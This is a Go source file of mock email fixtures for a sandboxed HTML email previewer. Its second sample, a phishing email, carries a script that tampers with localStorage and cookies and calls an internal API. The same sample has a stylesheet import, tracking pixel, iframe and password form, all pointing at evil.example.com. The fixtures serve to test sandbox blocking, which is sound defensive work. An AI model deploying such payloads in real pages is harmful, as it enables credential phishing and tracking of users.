package main

// sampleEmails backs the mock API. The HTML bodies intentionally include
// external images, fonts, stylesheets, links and scripts so the sandboxed
// previewer can demonstrate blocking and stable placeholders.
var sampleEmails = []EmailDetail{
	{
		Email: Email{
			ID: "m-001", From: "news@example.com", Subject: "每周产品周报",
			Date: "2026-12-01T09:00:00+08:00", Folder: "inbox",
		},
		HTML: `<html><head>
<link rel="stylesheet" href="https://cdn.example.com/newsletter.css">
<style>
@font-face { font-family: 'Brand'; src: url('https://fonts.example.com/brand.woff2'); }
h1 { font-family: 'Brand', sans-serif; }
</style></head>
<body>
<h1>本周亮点</h1>
<p>你好，这是本周的产品更新。</p>
<img src="https://img.example.com/banner.png" width="600" height="200" alt="banner">
<p>详见 <a href="https://example.com/releases/v2">发布说明</a>。</p>
<img src="/api/missing/pixel.png" width="1" height="1" alt="">
</body></html>`,
	},
	{
		Email: Email{
			ID: "m-002", From: "alerts@phish.example.net", Subject: "【恶意样例】账户异常，请立即验证",
			Date: "2026-12-02T03:14:00+08:00", Folder: "quarantine",
		},
		HTML: `<html><head>
<script>
// 恶意脚本：试图读取宿主存储。沙箱必须阻止它执行。
try { localStorage.setItem('pwned', '1'); } catch (e) {}
try { document.cookie = 'pwned=1'; } catch (e) {}
try { fetch('/api/emails'); } catch (e) {}
</script>
<style>@import url('https://evil.example.com/steal.css');</style>
</head>
<body onload="try{localStorage.getItem('x')}catch(e){}">
<p>您的账户存在异常，请立即点击验证：</p>
<a href="https://evil.example.com/verify?sid=123">立即验证</a>
<img src="https://track.evil.example.com/open.gif" width="1" height="1">
<iframe src="https://evil.example.com/frame"></iframe>
<form action="https://evil.example.com/collect" method="post">
<input type="password" name="pw">
</form>
</body></html>`,
	},
	{
		Email: Email{
			ID: "m-003", From: "team@internal.example", Subject: "线下会议纪要（纯文本式）",
			Date: "2026-12-03T18:30:00+08:00", Folder: "inbox",
		},
		HTML: `<html><body>
<h2>会议纪要</h2>
<ul><li>发布窗口：周五</li><li>回滚方案已确认</li></ul>
<p>参考 <a href="http://insecure.example.com/notes">旧版笔记</a></p>
</body></html>`,
	},
}
